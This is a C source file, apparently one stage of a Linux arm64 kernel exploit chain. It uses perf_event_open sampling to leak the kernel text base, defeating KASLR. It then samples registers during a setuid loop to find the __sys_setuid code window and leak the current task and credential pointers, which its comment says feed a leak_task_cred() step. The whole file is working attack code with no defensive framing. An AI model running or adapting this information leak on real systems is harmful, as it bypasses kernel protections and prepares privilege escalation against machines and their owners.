/* findwin.c — locate __sys_setuid / prepare_creds perf windows on a kernel
 * whose symbol offsets are unknown.
 *
 * 1) leak _text via perf min-IP trick (offset-free).
 * 2) sample IP + x21 + x23 during a failing setuid(12345) loop.
 * 3) bucket samples by (ip - _text) and report the most common register
 *    values per bucket.  The bucket where x23 is a constant kernel pointer
 *    (current) and x21 is a constant kernel pointer (current->cred) is the
 *    __sys_setuid body window we need for leak_task_cred().
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define KVA_MIN 0xffffff8000000000ULL
#define KVA_CTX 0xffffffffffffff00ULL
#define LINK_TEXT 0xffffff8008080000UL

static uint64_t ring_u64(const uint8_t *ring, uint64_t size, uint64_t pos)
{
    uint64_t v, off = pos & (size - 1);
    if (off + 8 <= size) {
        memcpy(&v, ring + off, 8);
    } else {
        uint8_t b[8];
        uint64_t first = size - off;
        memcpy(b, ring + off, first);
        memcpy(b + first, ring, 8 - first);
        memcpy(&v, b, 8);
    }
    return v;
}

static uint64_t leak_text_base(void)
{
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 100000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_CALLCHAIN;
    a.sample_max_stack = 32;
    a.disabled = 1;
    a.exclude_hv = 1;

    int fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { fprintf(stderr, "perf_event_open: %s\n", strerror(errno)); return 0; }

    long ps = sysconf(_SC_PAGESIZE);
    size_t map_size = (size_t)ps * 33;
    struct perf_event_mmap_page *m = mmap(NULL, map_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); return 0; }

    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 30000; i++) syscall(__NR_gettid);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();

    uint64_t head = m->data_head, tail = m->data_tail;
    uint64_t min = UINT64_MAX;
    uint8_t *ring = (uint8_t *)m + m->data_offset;
    uint64_t rs = m->data_size;

    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        uint64_t off = tail & (rs - 1);
        if (off + sizeof(h) <= rs) memcpy(&h, ring + off, sizeof(h));
        else { uint8_t b[sizeof(h)]; size_t f = rs - off; memcpy(b, ring + off, f);
               memcpy(b + f, ring, sizeof(h) - f); memcpy(&h, b, sizeof(h)); }
        if (h.size < sizeof(h) || tail + h.size > head) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            uint64_t pos = tail + sizeof(h);
            uint64_t ip = ring_u64(ring, rs, pos); pos += 16;
            uint64_t nr = ring_u64(ring, rs, pos); pos += 8;
            if (ip >= KVA_MIN && ip < KVA_CTX && ip < min) min = ip;
            for (uint64_t i = 0; i < nr && pos + 8 <= tail + h.size; i++) {
                uint64_t x = ring_u64(ring, rs, pos); pos += 8;
                if (x >= KVA_MIN && x < KVA_CTX && x < min) min = x;
            }
        }
        tail += h.size;
    }
    munmap(m, map_size); close(fd);
    if (min == UINT64_MAX) return 0;
    uint64_t image_base = min & ~0x1fffffULL;
    return image_base + 0x80000ULL;
}

/* ---- hash buckets keyed by (ip - text) >> 4 ---- */
#define HBITS 19
#define HSIZE (1u << HBITS)
struct bucket {
    uint64_t key;        /* (ip - text) >> 4 */
    uint32_t cnt;
    uint32_t rc21; uint64_t v21; uint32_t n21;
    uint32_t rc23; uint64_t v23; uint32_t n23;
    uint64_t v22; uint32_t n22;
};
static struct bucket *tab;

static struct bucket *getb(uint64_t key)
{
    uint32_t h = (uint32_t)((key * 0x9E3779B97F4A7C15ULL) >> (64 - HBITS));
    for (uint32_t i = 0; i < HSIZE; i++) {
        struct bucket *b = &tab[(h + i) & (HSIZE - 1)];
        if (b->key == key) return b;
        if (b->cnt == 0) { b->key = key; return b; }
    }
    return NULL;
}

static int cmpb(const void *a, const void *b)
{
    const struct bucket *x = a, *y = b;
    return (int)y->cnt - (int)x->cnt;
}

int main(void)
{
    uint64_t tb = leak_text_base();
    if (!tb) { printf("no slide\n"); return 1; }
    uint64_t slide = tb - LINK_TEXT;
    printf("_text=0x%llx slide=0x%llx\n", (unsigned long long)tb, (unsigned long long)slide);

    tab = calloc(HSIZE, sizeof(*tab));
    if (!tab) return 1;

    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 30;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << 21) | (1ULL << 22) | (1ULL << 23);
    a.disabled = 1;
    a.exclude_user = 1;
    a.exclude_hv = 1;

    int fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { printf("perf_event_open: %s\n", strerror(errno)); return 1; }
    long ps = sysconf(_SC_PAGESIZE);
    size_t msz = (size_t)ps * 65;
    struct perf_event_mmap_page *m = mmap(NULL, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) return 1;

    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 120000; i++) {
        syscall(SYS_setuid, 12345);
        syscall(__NR_gettid);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();

    uint64_t head = m->data_head, tail = m->data_tail;
    uint8_t *ring = (uint8_t *)m + m->data_offset;
    uint64_t rs = m->data_size;
    uint32_t nsamp = 0, nk = 0;

    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        uint64_t off = tail & (rs - 1);
        if (off + sizeof(h) <= rs) memcpy(&h, ring + off, sizeof(h));
        else { uint8_t b[sizeof(h)]; size_t f = rs - off; memcpy(b, ring + off, f);
               memcpy(b + f, ring, sizeof(h) - f); memcpy(&h, b, sizeof(h)); }
        if (h.size < sizeof(h) || tail + h.size > head) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            uint64_t pos = tail + sizeof(h);
            uint64_t ip = ring_u64(ring, rs, pos); pos += 8;
            uint64_t abi = ring_u64(ring, rs, pos); pos += 8;
            uint64_t x21 = ring_u64(ring, rs, pos); pos += 8;
            uint64_t x22 = ring_u64(ring, rs, pos); pos += 8;
            uint64_t x23 = ring_u64(ring, rs, pos);
            nsamp++;
            if (!abi || ip < tb || ip > tb + 0x4000000ULL) continue;
            nk++;
            uint64_t key = (ip - tb) >> 4;
            struct bucket *b = getb(key);
            if (!b) continue;
            b->cnt++;
            if (x21 >= KVA_MIN && x21 < KVA_CTX) {
                if (b->n21 == 0 || b->v21 == x21) { b->v21 = x21; b->n21++; }
                else if (b->n21 < 4) { b->rc21 = b->n21; b->n21 = 1; b->v21 = x21; } /* keep simple */
            }
            if (x22 >= KVA_MIN && x22 < KVA_CTX) {
                if (b->n22 == 0 || b->v22 == x22) { b->v22 = x22; b->n22++; }
                else if (b->n22 < 4) { b->n22 = 1; b->v22 = x22; }
            }
            if (x23 >= KVA_MIN && x23 < KVA_CTX) {
                if (b->n23 == 0 || b->v23 == x23) { b->v23 = x23; b->n23++; }
                else if (b->n23 < 4) { b->rc23 = b->n23; b->n23 = 1; b->v23 = x23; }
            }
        }
        tail += h.size;
    }
    printf("samples=%u in_kernel_text=%u\n", nsamp, nk);

    /* compact + sort */
    struct bucket *arr = calloc(HSIZE, sizeof(*arr));
    size_t n = 0;
    for (uint32_t i = 0; i < HSIZE; i++) if (tab[i].cnt) arr[n++] = tab[i];
    qsort(arr, n, sizeof(*arr), cmpb);
    size_t top = n;
    printf("distinct_buckets=%zu\n", n);
    for (size_t i = 0; i < top; i++) {
        printf("%2zu off=0x%08llx cnt=%u  x21=0x%llx(%u) x22=0x%llx(%u) x23=0x%llx(%u)\n",
               i, (unsigned long long)(arr[i].key << 4), arr[i].cnt,
               (unsigned long long)arr[i].v21, arr[i].n21,
               (unsigned long long)arr[i].v22, arr[i].n22,
               (unsigned long long)arr[i].v23, arr[i].n23);
    }
    return 0;
}
